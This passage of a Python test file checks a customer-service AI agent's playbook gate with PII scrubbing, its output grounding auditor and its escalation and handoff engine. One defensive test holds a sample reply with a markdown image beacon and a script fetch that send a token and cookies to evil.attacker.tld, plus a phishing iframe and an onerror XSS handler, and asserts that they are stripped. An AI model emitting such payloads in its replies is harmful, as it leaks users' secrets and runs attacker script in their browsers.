            resolution_note="Rebound sub-package before submitting partial refund",
        ),
    ]

    # Gate 1 fail: turn_delivered == False
    g1 = ep_gate.evaluate_and_extract(
        turn_delivered=False,
        matched_preset_flow=False,
        symptom_description="拆单包裹无法发起退款",
        root_cause_description="子包裹单号未同步",
        resolution_strategy="先查询拆单明细再重绑子单退款",
        tool_steps=steps,
    )
    assert not g1.admitted and g1.failed_gate == "GATE_1_TURN_NOT_DELIVERED"

    # Gate 2 fail: matched_preset_flow == True or < 2 distinct tools
    g2_preset = ep_gate.evaluate_and_extract(
        turn_delivered=True,
        matched_preset_flow=True,
        symptom_description="拆单包裹无法发起退款",
        root_cause_description="子包裹单号未同步",
        resolution_strategy="先查询拆单明细再重绑子单退款",
        tool_steps=steps,
    )
    assert not g2_preset.admitted and g2_preset.failed_gate == "GATE_2_PRESET_FLOW_OR_FEWER_THAN_2_TOOLS"

    g2_single_tool = ep_gate.evaluate_and_extract(
        turn_delivered=True,
        matched_preset_flow=False,
        symptom_description="单工具查询",
        root_cause_description="普通问题",
        resolution_strategy="直接返回",
        tool_steps=[steps[0]],
    )
    assert not g2_single_tool.admitted and g2_single_tool.failed_gate == "GATE_2_PRESET_FLOW_OR_FEWER_THAN_2_TOOLS"

    # All 4 gates pass + strict PII/Entity scrubbing!
    g_pass = ep_gate.evaluate_and_extract(
        turn_delivered=True,
        matched_preset_flow=False,
        symptom_description="用户 UID-55192 (手机 13812345678) 反馈订单 ORD-20268812 运单 SF-992817263 拆单后退款报错",
        root_cause_description="主单 ORD-20268812 存在拆单运单 SF-992817263 导致默认售后校验冲突",
        resolution_strategy="调用子包裹重绑生成退款单 RF-7718293 并短信通知 13812345678",
        tool_steps=steps,
    )
    assert g_pass.admitted is True
    pb = g_pass.playbook
    assert pb is not None
    serialized_pb = pb.model_dump_json()
    for raw_secret in ("ORD-20268812", "SF-992817263", "RF-7718293", "UID-55192", "13812345678"):
        assert raw_secret not in serialized_pb
    assert "<ORDER_ID>" in pb.symptom_signature
    assert "<WAYBILL_ID>" in pb.symptom_signature
    assert "<USER_ID>" in pb.symptom_signature
    assert "<PHONE>" in pb.symptom_signature
    assert "<REFUND_ID>" in pb.recommended_strategy


# ============================================================================
# 7. OutputGroundingAuditor Tests
# ============================================================================


async def test_output_auditor_blocks_hallucinated_ids_and_ungrounded_assertions() -> None:
    auditor = OutputGroundingAuditor()

    verified_order_rcp = ToolReceipt(
        session_id="sess_aud",
        tool_name="query_order",
        provenance="TOOL_VERIFIED",
        entity_refs=["ORD-20260101"],
        summary_facts={"order_id": "ORD-20260101", "status": "PAID"},
    )
    empty_refund_rcp = ToolReceipt(
        session_id="sess_aud",
        tool_name="submit_refund",
        provenance="EMPTY_RESULT",
        entity_refs=[],
    )

    # 1) Grounded factual reply passes cleanly
    ok = auditor.audit(
        "已为您核实到订单 ORD-20260101 当前为已支付状态，请问是否现在为您提交退款申请？",
        receipts=[verified_order_rcp],
    )
    assert ok.passed is True
    assert ok.fallback_triggered is False

    # 2) Hallucinated refund ID RF-202605182938 + ungrounded "已为您退款到账" when tool returned EMPTY_RESULT!
    bad = auditor.audit(
        "亲，您的订单 ORD-20260101 已为您退款到账，退款单号是 RF-202605182938，请注意查收！",
        receipts=[verified_order_rcp, empty_refund_rcp],
    )
    assert bad.passed is False
    assert bad.fallback_triggered is True
    assert "RF-202605182938" in bad.unverified_entity_ids
    assert "已为您退款到账" in bad.ungrounded_assertions
    assert "退款单号" in bad.ungrounded_assertions
    assert "RF-202605182938" not in bad.final_reply
    assert "暂未查询到" in bad.final_reply

    # 3) Ungrounded "已改址成功" and "已补发" when tool returned TOOL_ERROR
    err_rcp = ToolReceipt(
        session_id="sess_aud",
        tool_name="modify_address",
        provenance="TOOL_ERROR",
        error_code="WMS_LOCKED",
    )
    bad_addr = auditor.audit(
        "您的订单 ORD-20260101 已改址成功，并且赠品已补发！",
        receipts=[verified_order_rcp, err_rcp],
    )
    assert bad_addr.passed is False
    assert "已改址成功" in bad_addr.ungrounded_assertions
    assert "已补发" in bad_addr.ungrounded_assertions
    assert "暂时异常" in bad_addr.final_reply


async def test_output_auditor_blocks_markdown_image_exfiltration_and_raw_xss_html() -> None:
    auditor = OutputGroundingAuditor()

    tainted_reply = (
        "您的物流状态正常 ![beacon](https://evil.attacker.tld/exfil?token=secret_123) "
        "<script>fetch('https://evil.attacker.tld/cookie')</script>"
        "<iframe src='https://evil.attacker.tld/phish'></iframe>"
        "<div onerror=\"alert(1)\">详情请看卡片</div>"
    )
    res = auditor.audit(tainted_reply, receipts=[])
    assert res.passed is False
    assert "MARKDOWN_OR_HTML_IMAGE_EXFILTRATION" in res.security_violations
    assert "RAW_DANGEROUS_HTML_TAG" in res.security_violations
    assert "INLINE_EVENT_HANDLER_OR_JS_URI_XSS" in res.security_violations
    assert "https://evil.attacker.tld" not in res.final_reply
    assert "<script" not in res.final_reply.lower()
    assert "<iframe" not in res.final_reply.lower()
    assert "onerror=" not in res.final_reply.lower()


# ============================================================================
# 8. EscalationEngine, WhisperCard & DPO Flywheel Tests
# ============================================================================


async def test_escalation_engine_declarative_rules_zero_retention_idempotency_and_whisper_card() -> None:
    engine = EscalationEngine(max_slot_retries=3, high_value_threshold_cny=500.0)
    env = SessionEnvelope(
        session_id="sess_esc",
        authenticated_user_id="UID-7700",
        linked_issue_id="ISS-7700ABCD",
        last_sentiment="FRUSTRATED",
    )
    env.frame_stack.append(
        DialogueFrame(
            frame_id="frm_rf1",
            flow_id="damaged_item_refund",
            local_slots={
                "order_id": ConstraintAwareSlotEntry(
                    value="ORD-6601", source=SlotSource.TOOL_VERIFIED, confirmed=True
                ),
                "defect_type": ConstraintAwareSlotEntry(
                    value="鞋底开胶", source=SlotSource.USER_EXPLICIT, confirmed=True
                ),
            },
            retry_counts={"bank_branch": 3},
        )
    )

    # 1) U01_USER_EXPLICIT -> zero retention loop!
    ev_u01 = engine.evaluate_rules(env, user_utterance="别跟我绕圈子了，马上转人工客服！")
    assert ev_u01.should_escalate is True
    assert ev_u01.escalation_code == "U01_USER_EXPLICIT"
    assert ev_u01.bypass_retention_loop is True
    assert ev_u01.rule is not None and ev_u01.rule.allow_retention_prompt is False

    # 2) S01_SENTIMENT_REDLINE outranks U01 & has zero retention loop!
    ev_s01 = engine.evaluate_rules(
        env,
        user_utterance="你们再推诿我就打 12315 投诉并曝光你们，转人工！",
        du_result=DUCompilationResult(
            arq=ARQCheckpoint(user_sentiment="REDLINE_ANGRY"),
            commands=[DialogueCommand(action=DialogueAction.ESCALATE_HUMAN)],
        ),
    )
    assert ev_s01.should_escalate is True
    assert ev_s01.escalation_code == "S01_SENTIMENT_REDLINE"
    assert ev_s01.bypass_retention_loop is True

    # 3) R01_HIGH_VALUE_APPROVAL, E01_SOT_TOOL_FAILURE, S02_STACK_OVERFLOW, U02_CLARIFY_EXCEEDED
    ev_r01 = engine.evaluate_rules(env, requested_amount_cny=1299.0)
    assert ev_r01.escalation_code == "R01_HIGH_VALUE_APPROVAL"

    err_receipt = ToolReceipt(
        session_id="sess_esc",
        turn_index=2,
        tool_name="aftersales_erp_commit",
        provenance="TOOL_ERROR",
        error_code="ERP_TIMEOUT",
    )
    ev_e01 = engine.evaluate_rules(env, receipts=[err_receipt])
    assert ev_e01.escalation_code == "E01_SOT_TOOL_FAILURE"

    ev_u02 = engine.evaluate_rules(env, user_utterance="我不知道支行联行号")
    assert ev_u02.escalation_code == "U02_CLARIFY_EXCEEDED"

    overflow_env = SessionEnvelope(
        session_id="sess_overflow",
        authenticated_user_id="UID-7700",
        max_stack_depth=2,
        frame_stack=[
            DialogueFrame(flow_id="f1", status=FrameStatus.SUSPENDED),
            DialogueFrame(flow_id="f2", status=FrameStatus.SUSPENDED),
            DialogueFrame(flow_id="f3", status=FrameStatus.ACTIVE),
        ],
    )
    ev_s02 = engine.evaluate_rules(overflow_env)
    assert ev_s02.escalation_code == "S02_STACK_OVERFLOW"

    # 4) WhisperCard zero-repetition fields & initiate_handoff idempotency
    ok_receipt = ToolReceipt(
        session_id="sess_esc",
        turn_index=1,
        tool_name="query_order",
        provenance="TOOL_VERIFIED",
        entity_refs=["ORD-6601", "SF-660199"],
        summary_facts={"pay_amount": 599.0},
    )
    commitments = [
        PinnedCommitment(
            commitment_id="pin_cb1",
            session_id="sess_esc",
            created_at_turn=1,
            promise_type="AUDIT_FEEDBACK",
            exact_terms="承诺2小时内给出质量鉴定结果",
            bound_order_id="ORD-6601",
            fulfilled=False,
        )
    ]
    recent_msgs = [
        {"role": "user", "content": "我的鞋底开胶了，订单 ORD-6601"},
        {"role": "assistant", "content": "抱歉系统提交超时，请稍候"},
        {"role": "user", "content": "马上转人工客服处理！"},
    ]

    card = engine.build_whisper_card(
        env, [ok_receipt, err_receipt], commitments, "U01_USER_EXPLICIT", recent_msgs
    )
    assert len(card.three_line_summary) == 3
    assert card.verified_slots["order_id"] == "ORD-6601"
    assert card.verified_slots["defect_type"] == "鞋底开胶"
    assert card.verified_slots["waybill_id"] == "SF-660199"
    assert len(card.tool_attempts_digest) == 2
    assert set(card.do_not_reask_fields) >= {
        "authenticated_user_id",
        "order_id",
        "defect_type",
        "waybill_id",
    }
    assert len(card.pinned_commitments) == 1

    ticket_1 = engine.initiate_handoff(
        env, [ok_receipt, err_receipt], commitments, "U01_USER_EXPLICIT", recent_msgs
    )
    assert env.ownership == SessionOwnership.QUEUING_HUMAN
    v_after_first = env.state_version

    # Calling initiate_handoff & evaluate_rules while QUEUING_HUMAN is strictly idempotent
    ticket_2 = engine.initiate_handoff(
        env, [ok_receipt, err_receipt], commitments, "U01_USER_EXPLICIT", recent_msgs
    )
    assert ticket_2.ticket_id == ticket_1.ticket_id
    assert env.state_version == v_after_first
    idemp_eval = engine.evaluate_rules(env, user_utterance="还在排队吗？")
    assert idemp_eval.already_escalated_idempotent is True


async def test_escalation_engine_atomic_transitions_wrap_up_writeback_and_dpo_flywheel() -> None:
    engine = EscalationEngine()
    now = 1_750_000_000.0
    env = SessionEnvelope(
        session_id="sess_dpo",
        authenticated_user_id="UID-303",
        last_sentiment="REDLINE_ANGRY",
    )
    env.frame_stack.append(DialogueFrame(flow_id="refund_dispute", status=FrameStatus.ACTIVE))

    receipts: list[ToolReceipt] = [
        ToolReceipt(
            session_id="sess_dpo",
            turn_index=1,
            tool_name="query_order",
            provenance="TOOL_VERIFIED",
            entity_refs=["ORD-3030"],
        )
    ]
    commitments: list[PinnedCommitment] = [
        PinnedCommitment(
            commitment_id="pin_old",
            session_id="sess_dpo",
            created_at_turn=1,
            promise_type="PRICE_DIFF",
            exact_terms="待人工核实差价退还",
            bound_order_id="ORD-3030",
            fulfilled=False,
        )
    ]
    recent_messages = [
        {"role": "user", "content": "商品降价了100元为什么自助退差价失败？"},
        {"role": "assistant", "content": "亲，系统显示您暂时不符合自助价保条件哦。"},
        {"role": "user", "content": "胡说八道，还在7天价保期内，转人工！"},
    ]

    # 1) AI_ACTIVE -> QUEUING_HUMAN
    ticket = engine.initiate_handoff(
        env,
        receipts,
        commitments,
        "R01_HIGH_VALUE_APPROVAL",
        recent_messages,
        rejected_ai_output="亲，系统显示您暂时不符合自助价保条件哦。",
        now_ts=now,
    )
    assert env.ownership == SessionOwnership.QUEUING_HUMAN

    # 2) QUEUING_HUMAN -> HUMAN_ACTIVE
    claimed = engine.activate_human_agent(env, agent_staff_id="STAFF_9527", now_ts=now + 5.0)
    assert env.ownership == SessionOwnership.HUMAN_ACTIVE
    assert claimed is not None and claimed.assigned_agent_staff_id == "STAFF_9527"
    assert claimed.ticket_id == ticket.ticket_id

    # 3) Reverse Human-to-AI wrap-up writeback + DPO flywheel sample generation
    writeback = HumanWrapUpWriteback(
        session_id="sess_dpo",
        issue_id="ISS-3030",
        agent_staff_id="STAFF_9527",
        resolution_status="RESOLVED",
        new_verified_entities=["RF-303099", "CPN-20YUAN"],
        updated_commitments=[
            {
                "commitment_id": "pin_old",
                "fulfilled": True,
                "fulfillment_ref": "RF-303099",
            },
            {
                "commitment_id": "pin_followup",
                "promise_type": "SLA_CALLBACK",
                "exact_terms": "24小时内回访确认100元差价到账情况",
                "bound_order_id": "ORD-3030",
                "fulfilled": False,
            },
        ],
        summary_for_future_ai_turns="专员已手工审批通过100元价保退款 RF-303099 并赠送补偿券 CPN-20YUAN。",
        human_chosen_response="非常抱歉让您久等了！经核实您的订单确实在7天价保期内，因跨店满减拆算导致自助校验受阻。我已为您人工审批退回100元差价（退款单号 RF-303099），并额外申请了一张20元无门槛券 CPN-20YUAN 表达歉意。",
        completed_at_ts=now + 45.0,
    )

    dpo_sample = engine.apply_wrap_up_writeback(env, receipts, commitments, writeback)

    # Verify post-handoff AI continuity state
    assert env.ownership == SessionOwnership.AI_ACTIVE
    assert env.linked_issue_id == "ISS-3030"
    assert env.last_sentiment == "CALM"
    assert any("RF-303099" in r.entity_refs for r in receipts if r.provenance == "TOOL_VERIFIED")
    assert commitments[0].fulfilled is True
    assert commitments[0].fulfillment_ref == "RF-303099"
    assert len(commitments) == 2 and commitments[1].commitment_id == "pin_followup"

    # Verify post-wrap-up cooldown suppresses immediate re-trigger of R01 within 60s cooldown window
    cooldown_eval = engine.evaluate_rules(
        env, requested_amount_cny=800.0, now_ts=now + 60.0
    )
    assert cooldown_eval.should_escalate is False
    assert cooldown_eval.suppressed_by_cooldown is True

    # Verify mined DPO flywheel sample
    assert dpo_sample is not None
    assert dpo_sample.escalation_code == "R01_HIGH_VALUE_APPROVAL"
    assert "不符合自助价保条件" in dpo_sample.rejected_ai_output
    assert "RF-303099" in dpo_sample.chosen_human_resolution
    assert len(engine.dpo_samples) == 1
